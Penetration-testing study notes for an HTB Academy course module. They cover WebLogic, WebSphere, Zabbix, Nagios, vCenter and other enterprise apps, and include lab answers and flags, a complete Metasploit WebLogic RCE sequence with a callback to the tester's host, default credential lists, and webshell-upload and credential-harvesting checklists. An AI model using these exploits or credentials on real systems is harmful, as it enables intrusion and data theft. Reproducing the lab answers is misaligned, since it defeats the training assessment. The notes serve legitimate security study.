---
tags:
  - cpts
  - penetration-testing
  - "Other Notable Applications"
date: "{{DATE}}"
status: complete
difficulty: intermediate

---
---

---

# 📝 Other Notable Applications - Quick Reference

> [!ABSTRACT] Objective
> Reference guide for additional applications commonly encountered during penetration tests with their attack vectors, default credentials, and exploitation methodologies.

> [!INFO] Overview
> Beyond the main applications covered in this module, penetration testers encounter many other applications in enterprise environments. This reference covers **common vulnerabilities**, **default credentials**, and **attack techniques** for frequently seen applications.

---

## 🧪 HTB Academy Lab Solutions

> [!SUCCESS] Lab 1: Application Identification
> **Question:** "Enumerate the target host and identify the running application. What application is running?"
> 
> **Methodology:**
> ```bash
> # Standard enumeration
> nmap -sV -sC target
> # Expected: WebLogic server identification
> ```
> **HTB Answer:** `WebLogic`

> [!SUCCESS] Lab 2: WebLogic RCE Exploitation
> **Question:** "Enumerate the application for vulnerabilities. Gain remote code execution and submit the contents of the flag.txt file on the administrator desktop."
> 
> **Method: Metasploit WebLogic RCE**
> ```bash
> # Launch Metasploit
> msfconsole -q
> 
> # Use WebLogic RCE module
> use multi/http/weblogic_admin_handle_rce
> 
> # Set target options
> set RHOSTS STMIP
> set SRVHOST PWNIP  
> set LHOST PWNIP
> 
> # Execute exploit
> exploit
> 
> # In Meterpreter session:
> cat C:/Users/Administrator/Desktop/flag.txt
> ```
> **HTB Answer:** `w3b_l0gic_RCE!`

---

## 🏢 Notable Applications

> [!ATTENTION] 🔧 Application Servers
> **Axis2**
> - **Description:** Web services framework (often hosted on Tomcat).
> - **Attack Vectors:** Default admin credentials, AAR file upload.
> - **Exploitation:** Upload webshell via AAR service files.
> - **Tools:** Metasploit modules available.
> 
> **WebSphere**
> - **Description:** IBM Java EE application server.
> - **Attack Vectors:** Default credentials, WAR file deployment.
> - **Default Creds:** `system:manager`
> - **Exploitation:** Deploy WAR files for RCE.
> - **Vulnerabilities:** Many Java deserialization vulnerabilities.
> 
> **WebLogic**
> - **Description:** Oracle Java EE application server.
> - **Attack Vectors:** Deserialization RCE, default credentials.
> - **Common Ports:** `7001`, `7002`
> - **Vulnerabilities:** 190+ reported CVEs (Unauthenticated RCE prevalent from 2007-2021).

> [!ATTENTION] 📊 Monitoring Systems
> **Zabbix**
> - **Description:** Open-source network monitoring.
> - **Attack Vectors:** SQL injection, auth bypass, RCE via API.
> - **Vulnerabilities:** XSS, LDAP disclosure, command injection.
> - **API Abuse:** Remote command execution capabilities via the Zabbix API.
> - **HTB Reference:** *Zipper* box.
> 
> **Nagios**
> - **Description:** System/network monitoring solution.
> - **Attack Vectors:** Multiple RCE vectors, privilege escalation.
> - **Default Creds:** `nagiosadmin:PASSW0RD` (or `nagiosadmin:nagios`)
> - **Vulnerabilities:** SQL injection, code injection, XSS, wide variety of CVEs over the years.

> [!ATTENTION] 🔍 Data & Search
> **Elasticsearch**
> - **Description:** Search and analytics engine (NoSQL).
> - **Attack Vectors:** Various CVEs, severe misconfigurations.
> - **Common Issues:** Open instances without authentication, massive data exposure.
> - **Common Ports:** `9200` (HTTP API), `9300` (Internal Transport).
> - **HTB Reference:** *Haystack* box.

> [!ATTENTION] 🏗️ Enterprise Applications
> **vCenter**
> - **Description:** VMware management platform.
> - **Attack Vectors:** Weak credentials, critical CVE exploits.
> - **Notable CVEs:** Apache Struts 2 RCE, CVE-2021-22005 (OVA upload RCE).
> - **Impact:** Often runs as `SYSTEM` or Domain Admin; compromise equals total infrastructure takeover.
> - **Platforms:** Windows and Linux appliances.
> 
> **SharePoint / Wikis**
> - **Description:** Collaboration platforms, internal wikis.
> - **Attack Vectors:** Known CVEs, search functionality abuse (dorking).
> - **Data Sources:** Document repositories, credential discovery.
> - **Common Finds:** Hardcoded valid credentials in internal documentation or scripts.
> 
> **DotNetNuke (DNN)**
> - **Description:** Open-source C# CMS.
> - **Attack Vectors:** Auth bypass, directory traversal.
> - **Vulnerabilities:** File upload bypass, arbitrary file download.
> - **Framework:** .NET-based (requires Windows/IIS exploitation techniques).

---

## ⚔️ Quick Attack Methodology

> [!EXAMPLE] 1. Fingerprinting
> ```bash
> # Identify application and version
> nmap -sV -sC target
> nikto -h http://target
> whatweb target
> ```

> [!EXAMPLE] 2. Default Credentials
> ```text
> # Common default combinations to test immediately
> admin:admin
> admin:password
> system:manager         # WebSphere
> nagiosadmin:PASSW0RD   # Nagios
> prtgadmin:prtgadmin    # PRTG
> ```

> [!EXAMPLE] 3. Version-Specific Exploits
> ```bash
> # Search for known exploits
> searchsploit application_name version
> nmap --script vuln target
> ```

> [!CHECK] 4. Built-in Functionality Abuse
> - **File upload** capabilities (WAR, AAR, JSP, ASPX).
> - **Command execution** features (Script consoles, notification parameters).
> - **API endpoints** for automation and unintended actions.
> - **Administrative functions** (User creation, backup exports).

---

## 📋 Assessment Strategy

> [!TODO] Discovery Phase
> - [ ] 🔍 **Port scanning** - Identify all running services (especially non-standard ports like 7001, 8000, 8080, 9200).
> - [ ] 📊 **Service enumeration** - Version and configuration detection.
> - [ ] 🎯 **Application mapping** - Create comprehensive inventory of the attack surface.

> [!TODO] Exploitation Phase
> - [ ] 🔑 **Default credentials** testing (Always try these first!).
> - [ ] 🐛 **Known vulnerability** exploitation (Searchsploit / Metasploit).
> - [ ] ⚙️ **Built-in functionality** abuse (Script consoles, API abuse).
> - [ ] 📁 **File upload** and deployment attacks (Webshells).

> [!TODO] Intelligence Gathering
> - [ ] 📄 **Document repositories** searching (SharePoint, Wikis).
> - [ ] 🔐 **Credential harvesting** from files and configs.
> - [ ] 🏗️ **Infrastructure mapping** via monitoring tool configs (PRTG, Zabbix).
> - [ ] 🔗 **Lateral movement** opportunities using harvested secrets.

---

## 🧠 Key Takeaways

> [!TLDR] Common Attack Patterns
> - 🔓 **Default credentials** remain unchanged on internal enterprise apps.
> - 📦 **File upload** functionality is the fastest path to a webshell.
> - 🔧 **Built-in features** (like script consoles or notifications) often bypass WAFs and AV.
> - 📊 **API abuse** allows for automation and unauthenticated RCE.

> [!TLDR] High-Impact Targets
> - **Monitoring systems** (PRTG, Zabbix, Nagios) = Total network visibility and often SYSTEM creds.
> - **Virtualization platforms** (vCenter) = Complete infrastructure control.
> - **Application servers** (WebLogic, WebSphere) = Web application hosting and deserialization RCE.
> - **Document repositories** (SharePoint) = Goldmines for credential discovery.

> [!ATTENTION] Assessment Pro Tips
> - 📋 Always check for **default credentials** first. It saves hours of exploit debugging.
> - 🔍 Look for **file upload** functionality in every authenticated portal.
> - 📚 Search documentation for **API endpoints** (Swagger UI, `/api/v1/`).
> - 🎯 Focus heavily on **administrative interfaces** rather than the public-facing marketing pages.
> 
> **💡 Final Thought:** Many enterprises run hundreds of different applications. Develop a systematic approach to quickly identify, fingerprint, and test each one. Often the most critical vulnerabilities are in lesser-known monitoring or management applications running with high privileges.